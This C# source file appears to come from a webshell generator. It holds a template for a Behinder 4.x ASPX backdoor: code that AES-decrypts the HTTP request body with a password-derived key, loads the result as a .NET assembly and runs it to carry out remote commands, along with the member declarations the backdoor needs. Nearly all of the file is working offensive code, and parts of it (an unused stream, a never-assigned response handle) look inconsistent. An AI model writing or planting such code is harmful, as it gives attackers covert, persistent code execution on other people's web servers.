namespace NMG.Shells;

/// <summary>
/// Behinder 4.x (.NET/aspx) protocol payload template.
///
/// Protocol alignment (verified end-to-end against Behinder 4.07 and 4.1 official
/// clients, TransProtocol id=28 "default_aes", type=aspx):
///   request body  = Base64( AES-128-ECB-PKCS7( key = UTF8(md5(password)[0:16]) ) )
///   plaintext     = &lt;payload DLL bytes&gt; + "~~~~~~" + "k:Base64Utf8(v),k2:..." (no trailing comma)
///   response body = Base64( AES-128-ECB-PKCS7( '{"status":"..","msg":".."}' ) )
///
/// The payload DLL (e.g. Echo.dll / Cmd.dll) exposes a type named "U". Its Decrypt /
/// Encrypt helpers are resolved *reflectively against the hosting page*, so the page
/// that hosts this trigger must declare both methods with the semantics above
/// (see Templates/BehinderPageTemplate.cs).
///
/// The DLL itself embeds the literal "~~~~~~" at a fixed offset (0x408 in Echo.dll),
/// so the client-side frame is appended after the full DLL. The server never has to
/// parse the split point: it loads the decrypted bytes as an assembly, and "U" reads
/// the trailing frame from the request stream.
/// </summary>
public static class BehinderNet
{
    /// <summary>
    /// Behinder trigger logic: read raw body (the whole body is Base64 text), decrypt,
    /// then Assembly.Load + CreateInstance("U"). "U" consumes the frame from the request
    /// stream (it re-reads / seeks the InputStream) and writes the encrypted response itself.
    /// </summary>
    public const string TriggerBlock = """
        System.Web.HttpContext Ctx = System.Web.HttpContext.Current;
        System.Web.HttpResponse Resp = Ctx.Response;
        try
        {
            if (Ctx.Request.InputStream.Length > 0)
            {
                int contentLength = (int)Ctx.Request.InputStream.Length;
                byte[] rawData = new byte[contentLength];
                Ctx.Request.InputStream.Read(rawData, 0, contentLength);
                // Rewind so the Behinder payload DLL ("U") can re-read the frame itself.
                Ctx.Request.InputStream.Seek(0, System.IO.SeekOrigin.Begin);

                // Behinder aspx (id=28 default_aes) decrypts: Base64 -> AES-128-ECB/PKCS7
                byte[] encData = System.Convert.FromBase64String(
                    System.Text.Encoding.UTF8.GetString(rawData));
                byte[] aesKey = new System.Security.Cryptography.MD5CryptoServiceProvider()
                    .ComputeHash(System.Text.Encoding.UTF8.GetBytes({{PASSWORD}}));
                byte[] key16 = new byte[16];
                Array.Copy(aesKey, key16, 16);
                System.Security.Cryptography.RijndaelManaged aes =
                    new System.Security.Cryptography.RijndaelManaged();
                aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                aes.Key = key16;
                aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                byte[] decData = aes.CreateDecryptor().TransformFinalBlock(encData, 0, encData.Length);

                if (payload == null)
                {
                    payload = (System.Reflection.Assembly)typeof(System.Reflection.Assembly).GetMethod("Load",
                        new System.Type[] { typeof(byte[]) }).Invoke(null, new object[] { decData });
                }
                else
                {
                    // "U" performs the full Behinder request/response cycle: it reads the
                    // frame from InputStream and writes the Base64(AES(...)) response bytes
                    // to the response stream supplied through the Equals(obj) trick.
                    System.IO.MemoryStream outStream = new System.IO.MemoryStream();
                    object o = payload.CreateInstance("U");
                    o.Equals(Resp.OutputStream);
                    o.Equals(respStream);
                    o.ToString();
                    Resp.ContentType = "application/octet-stream";
                    Resp.Flush();
                }
            }
        }
        catch (Exception)
        {
        }
        """;

    public const string MembersBlock = """
        public string password = {{PASSWORD}};
        private System.Reflection.Assembly payload;
        // Behinder payload DLLs write their encrypted response through the stream handed
        // over by the Equals(obj) probing convention; keep a handle so the trigger can pass it.
        private System.IO.Stream respStream;
        public static bool load = false;
        """;
}
